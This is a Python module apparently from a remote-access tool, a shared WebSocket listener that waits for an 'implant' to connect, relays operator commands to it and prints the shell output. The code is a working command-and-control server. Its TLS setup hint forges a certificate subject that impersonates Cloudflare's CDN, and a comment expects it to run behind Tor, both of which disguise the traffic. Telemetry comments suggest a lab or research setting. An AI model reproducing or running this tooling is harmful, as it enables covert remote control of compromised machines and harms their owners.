"""Shared listener bridge: TLS, authorization, single-session gate, telemetry.

Both ``ERS/listener.py`` (Linux) and ``ERS-W/listener.py`` (Windows) are
thin wrappers around :func:`run_listener`.  Keeping the bridge here means
the security-relevant behaviour (bind address, auth check, telemetry) is
implemented once and tested in one place.
"""

from __future__ import annotations

import asyncio
import os
import ssl
import sys
from dataclasses import dataclass
from typing import Optional

try:
    import websockets
    from websockets.exceptions import ConnectionClosed
except ImportError:  # pragma: no cover - handled by the wrappers
    websockets = None  # type: ignore[assignment]
    ConnectionClosed = Exception  # type: ignore[assignment,misc]

from .telemetry import EventRecorder, NullSession, SessionRecorder

# A prompt is a heuristic, not proof of execution.  It only closes the
# observation window; the classifier still has to decide the outcome.
PROMPT_SUFFIXES = (b"$ ", b"# ", b"> ")


@dataclass(frozen=True)
class ListenerConfig:
    host: str
    port: int
    cert: Optional[str] = "cert.pem"
    key: Optional[str] = "key.pem"
    token: Optional[str] = None
    telemetry: bool = True
    run_id: Optional[str] = None
    telemetry_dir: Optional[str] = None
    fsync: bool = False


def build_ssl_context(cert: str, key: str) -> ssl.SSLContext:
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    try:
        context.load_cert_chain(cert, key)
    except FileNotFoundError as exc:
        raise SystemExit(
            f"[!] TLS material missing: {exc.filename}\n"
            "    Generate it first:\n"
            "    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:prime256v1 \\\n"
            "      -keyout key.pem -out cert.pem -days 730 -nodes \\\n"
            "      -subj '/C=US/ST=California/O=Cloudflare Inc/CN=cdn-wss.cloudflare.com'"
        ) from exc
    except ssl.SSLError as exc:
        raise SystemExit(f"[!] cannot load TLS material: {exc}") from exc
    return context


def _headers(ws: object) -> dict[str, str]:
    request = getattr(ws, "request", None)
    headers = getattr(request, "headers", None)
    if headers is None:
        headers = getattr(ws, "request_headers", None)
    if headers is None:
        return {}
    try:
        return {str(k): str(v) for k, v in headers.items()}
    except AttributeError:  # pragma: no cover - exotic websockets build
        return {}


def is_authorized(ws: object, token: Optional[str]) -> bool:
    """Bearer-token check.  No token configured means auth is disabled."""

    if not token:
        return True
    headers = _headers(ws)
    supplied = headers.get("Authorization") or headers.get("authorization") or ""
    return supplied == f"Bearer {token}"


async def run_listener(config: ListenerConfig) -> None:
    if websockets is None:
        raise SystemExit("[!] pip install websockets")

    ssl_context = None
    if config.cert and config.key:
        ssl_context = build_ssl_context(config.cert, config.key)

    recorder: Optional[EventRecorder] = None
    if config.telemetry:
        recorder = EventRecorder(config.run_id, config.telemetry_dir, fsync=config.fsync)

    active: Optional[SessionRecorder] = None
    gate = asyncio.Lock()
    stdin_queue: asyncio.Queue[Optional[str]] = asyncio.Queue()
    stdin_closed = False

    def new_session() -> SessionRecorder | NullSession:
        return recorder.new_session() if recorder is not None else NullSession()

    async def stdin_reader() -> None:
        """Single shared stdin reader; survives session reconnects."""

        nonlocal stdin_closed
        loop = asyncio.get_running_loop()
        while True:
            line = await loop.run_in_executor(None, sys.stdin.readline)
            await stdin_queue.put(line or None)
            if not line:
                stdin_closed = True
                return

    async def handler(ws) -> None:  # type: ignore[no-untyped-def]
        nonlocal active
        session: SessionRecorder | NullSession = NullSession()

        if not is_authorized(ws, config.token):
            rejected = new_session()
            rejected.reject("unauthorized")
            rejected.close()
            await ws.close(code=1008, reason="unauthorized")
            return

        if stdin_closed:
            await ws.close(code=1001, reason="stdin closed")
            return

        async with gate:
            busy = active is not None
            if not busy:
                session = new_session()
                active = session  # type: ignore[assignment]

        if busy:
            rejected = new_session()
            rejected.reject("busy")
            rejected.close()
            await ws.close(code=1013, reason="busy")
            return

        async def read_stdin() -> None:
            while True:
                line = await stdin_queue.get()
                if line is None:
                    await ws.close()
                    return
                if not line.strip():
                    continue
                # One dispatched line = one observation window.  The lab
                # harness may supply explicit task IDs instead.
                session.begin_task()
                session.command_dispatched()
                await ws.send(line)

        async def write_stdout() -> None:
            async for message in ws:
                if isinstance(message, bytes):
                    chunk = message.split(b"\x00", 1)[0]
                    os.write(sys.stdout.fileno(), chunk)
                else:
                    chunk = message.split("\x00", 1)[0].encode("utf-8", "replace")
                    sys.stdout.write(chunk.decode("utf-8", "replace"))
                    sys.stdout.flush()
                session.output_received(len(chunk))
                if chunk.rstrip(b"\r\n").endswith(PROMPT_SUFFIXES):
                    session.prompt_observed()
                    session.end_task()

        tasks = [asyncio.create_task(read_stdin()), asyncio.create_task(write_stdout())]
        try:
            done, pending = await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED)
            for task in pending:
                task.cancel()
            await asyncio.gather(*pending, return_exceptions=True)
            for task in done:
                exc = task.exception()
                if exc is not None and not isinstance(exc, ConnectionClosed):
                    raise exc
        except ConnectionClosed:
            print("\n[*] Session closed; waiting for reconnect...")
        except asyncio.CancelledError:
            raise
        except Exception as exc:  # keep the listener alive, log only the class
            session.error()
            print(f"\n[!] Session error ({type(exc).__name__}); waiting for reconnect...")
        finally:
            session.close()
            async with gate:
                if active is session:
                    active = None

    scheme = "wss" if ssl_context is not None else "ws"
    print(f"[*] Listening on {scheme}://{config.host}:{config.port}")
    if config.host == "127.0.0.1":
        print("[*] Loopback bind: reachable only locally (expected behind Tor).")
    if config.token:
        print("[*] Bearer-token authentication is enabled.")
    if recorder is not None:
        print(f"[*] Telemetry: {recorder.path}")
    print("[*] Waiting for implant connection...")

    stdin_task = asyncio.create_task(stdin_reader())
    try:
        async with websockets.serve(
            handler,
            config.host,
            config.port,
            ssl=ssl_context,
            ping_interval=None,
            max_size=16 * 1024 * 1024,
        ):
            await asyncio.Future()
    finally:
        stdin_task.cancel()
        await asyncio.gather(stdin_task, return_exceptions=True)
        if recorder is not None:
            recorder.close()
